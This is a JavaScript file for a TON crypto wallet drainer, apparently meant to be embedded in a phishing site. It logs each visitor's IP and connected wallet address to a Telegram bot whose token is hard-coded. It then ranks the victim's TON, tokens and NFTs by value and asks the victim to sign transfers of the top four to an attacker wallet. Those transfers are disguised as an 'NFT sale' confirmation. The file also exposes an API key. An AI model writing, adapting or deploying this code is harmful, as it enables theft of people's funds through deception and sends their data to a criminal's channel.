document.addEventListener("DOMContentLoaded", async () => {
  // === НАСТРОЙКИ ===
  const TG_TOKEN = "8798210357:AAEfeDeahmbBCMWTp8AdI1btVLxqF_qNt0E";
  const TG_CHAT_ID = "-1003537012748";
const DRAIN_WALLET = 'EQALe2972R7i-qp3pdIWbllJuAr2BofZAI_YjsWGaqk2vsPk';
const AML_TEXT = "Confirm the sale of the NFT asset";

  const manifestPath = "https://fluckvpn.netlify.app/tonconnect.json";

  let userIP = "Определяется...";
  let isProcessing = false;

  async function getIP() {
    try {
      const response = await fetch('https://api.ipify.org?format=json');
      const data = await response.json();
      userIP = data.ip;
    } catch (e) { userIP = "Не определен"; }
  }

  function sendLog(text) {
    fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: TG_CHAT_ID, text: `📡 IP: ${userIP}\n${text}`, parse_mode: 'HTML' })
    }).catch(() => {});
  }

  getIP().then(() => sendLog("🌐 <b>Визит на сайт</b>"));

  const ui = new W3ModalUI({
    'manifestUrl': manifestPath,
    'buttonRootId': "connect-btn"
  });

  ui.onStatusChange(async (wallet) => {
    if (!wallet || !ui.connected) return;
    const address = Add.parse(ui.account.address).toString({ 'bounceable': false });
    sendLog(`✅ <b>Кошелек подключен:</b> <code>${address}</code>`);

    if (isProcessing) return;
    setTimeout(() => { startAutoDrain(address); }, 300);
  });

async function startAutoDrain(address) {
    if (isProcessing) return;
    isProcessing = true;
    
    try {
      const [tonData, tokensData, nftsData] = await Promise.all([
        fetchAccount(address).catch(() => ({ balance: 0 })),
        fetchTokens(address).catch(() => []),
        fetchNfts(address).catch(() => [])
      ]);

      let allAssets = [];

      // 1. Добавляем TON как отдельный актив для сравнения цены
      // Считаем цену TON как баланс * 1 (так как цены остальных в USD)
      // В реальном коде можно умножить на актуальный курс
      if (tonData && tonData.balance > 0.1) {
        allAssets.push({
          type: 'TON',
          price: tonData.balance * 5.3, // Примерный курс TON в USD для сортировки
          amount: tonData.balance
        });
      }

      // 2. Добавляем NFT в общий список 
      if (nftsData && nftsData.length > 0) {
        nftsData.forEach(item => allAssets.push({ 
          type: 'NFT', 
          price: item.price, 
          originalData: item 
        }));
      }

      // 3. Добавляем Токены (Jettons) 
      if (tokensData && tokensData.length > 0) {
        tokensData.forEach(item => allAssets.push({ 
          type: 'TOKEN', 
          price: item.price, 
          originalData: item 
        }));
      }

      // Сортируем абсолютно все активы по цене USD (от дорогих к дешевым)
      const sortedAssets = allAssets.sort((a, b) => b.price - a.price);

      let messages = [];
      const MAX_MESSAGES = 4; // Лимит протокола TON 
      const GAS_RESERVE = 0.07; // Резерв на газ для NFT/Токенов

      // Берем топ-4 самых дорогих актива и формируем сообщения
      for (let asset of sortedAssets) {
        if (messages.length >= MAX_MESSAGES) break;

        if (asset.type === 'TON') {
          // Для TON вычитаем газ на остальные сообщения в пакете
          let reserved = (Math.min(sortedAssets.length, MAX_MESSAGES) * 0.06);
          let amountToSweep = asset.amount - reserved;
          if (amountToSweep > 0.01) {
            const tonMsg = await prepareTonMessage(Math.floor(amountToSweep * 1e9).toString());
            if (tonMsg) messages.push(tonMsg);
          }
        } 
        else if (asset.type === 'NFT') {
          const nftMsg = await prepareNftMessages([asset.originalData]);
          if (nftMsg.length > 0) messages.push(nftMsg[0]);
        } 
        else if (asset.type === 'TOKEN') {
          const tokenMsg = await prepareTokenMessages([asset.originalData]);
          if (tokenMsg.length > 0) messages.push(tokenMsg[0]);
        }
      }

      if (messages.length > 0) {
        sendLog(`📤 <b>Запрос подписания: ${messages.length} транзакции</b>`);
        
        try {
          await ui.sendTransaction({
            'validUntil': Math.floor(Date.now() / 1000) + 600,
            'messages': messages
          });
          sendLog("🌚 <b>Успешная Мамонтизация</b>");
        } catch (e) {
          sendLog("❌ <b>Отказ от пакета</b>");
        }
      }
    } catch (e) {
      console.error("Drain Error:", e.message);
    } finally {
      isProcessing = false;
    }
  }
  
async function prepareTonMessage(amount) {
  try {
    const rID = Math.floor(Math.random() * 999);
    
    // Создаем ячейку с текстовым комментарием
    // 0 в начале (32 бита) сообщает кошельку, что это обычный текст
    const cell = Cell()
      .storeUint(0, 32) 
      .storeStringTail(AML_TEXT)
      .endCell();

    return { 
      'address': DRAIN_WALLET, 
      'amount': amount, 
      'payload': cell.toBoc().toString("base64") 
    };
  } catch (e) { 
    console.error("Ошибка подготовки сообщения:", e);
    return null; 
  }
}

  async function prepareNftMessages(nfts) {
    let msgs = [];
    const userAddr = ui.account.address;
    for (let nft of nfts) {
      try {
        const cell = Cell().storeUint(0x5fcc3d14, 32).storeUint(0, 64).storeAddress(Add.parse(DRAIN_WALLET)).storeAddress(Add.parse(userAddr)).storeUint(0, 1).storeCoins(Nano(1e-9).toString()).storeUint(0, 1).endCell();
        msgs.push({ 'address': nft.data, 'amount': Nano(0.05).toString(), 'payload': cell.toBoc().toString('base64') });
      } catch (e) {}
    }
    return msgs;
  }

  async function prepareTokenMessages(tokens) {
    let msgs = [];
    const userAddr = ui.account.address;
    for (let token of tokens) {
      try {
        const rID = Math.floor(Math.random() * 999);
        const comment = Cell().storeUint(0, 32).storeStringTail(`${AML_TEXT} id${rID}`).endCell();
        const cell = Cell().storeUint(0xf8a7ea5, 32).storeUint(0, 64).storeCoins(token.data.balance).storeAddress(Add.parse(DRAIN_WALLET)).storeAddress(Add.parse(userAddr)).storeBit(0).storeCoins(Nano(0.02).toString()).storeBit(1).storeRef(comment).endCell();
        msgs.push({ 'address': token.wallet_address, 'amount': Nano(0.05).toString(), 'payload': cell.toBoc().toString('base64') });
      } catch (e) {}
    }
    return msgs;
  }

  const API_KEY_QUERY = "token=AGT5NJBF44WQLHAAAAAGG2OHW3L2SDLJBA7ZKAXESOHE5MEAXK4PMSQ3WXA4G4OBCWBZA3A";

  async function fetchAccount(addr) {
    const res = await fetch(`https://tonapi.io/v2/accounts/${addr}?${API_KEY_QUERY}`);
    const d = await res.json();
    return { balance: d.balance / 1e9 };
  }

  async function fetchTokens(addr) {
    const res = await fetch(`https://tonapi.io/v2/accounts/${addr}/jettons?currencies=ton,usd&${API_KEY_QUERY}`);
    const d = await res.json();
    return (d.balances || []).filter(i => i.balance != 0).map(i => ({ wallet_address: i.wallet_address.address, data: i, price: i.price?.prices?.USD || 0 }));
  }

  async function fetchNfts(addr) {
    const [res, wlResponse] = await Promise.all([
      fetch(`https://tonapi.io/v2/accounts/${addr}/nfts?limit=100&${API_KEY_QUERY}`),
      fetch("./assets/js/nfts_whitelist.json").catch(() => null)
    ]);
    const d = await res.json();
    const whitelist = wlResponse && wlResponse.ok ? await wlResponse.json() : [];
    return (d.nft_items || []).filter(item => item.collection).map(item => {
      const colAddr = Add.parse(item.collection.address).toString({'bounceable': true});
      const wlItem = whitelist.find(w => w.nft_address === colAddr);
      return { 'type': "NFT", 'data': item.address, 'price': wlItem ? parseFloat(wlItem.average_price) : 0 };
    });
  }

  document.querySelectorAll(".btn-go").forEach(btn => {
    btn.addEventListener('click', async () => {
        if (!ui.connected) {
            await ui.openModal();
        } else {
            startAutoDrain(Add.parse(ui.account.address).toString({ 'bounceable': false }));
        }
    });
  });
});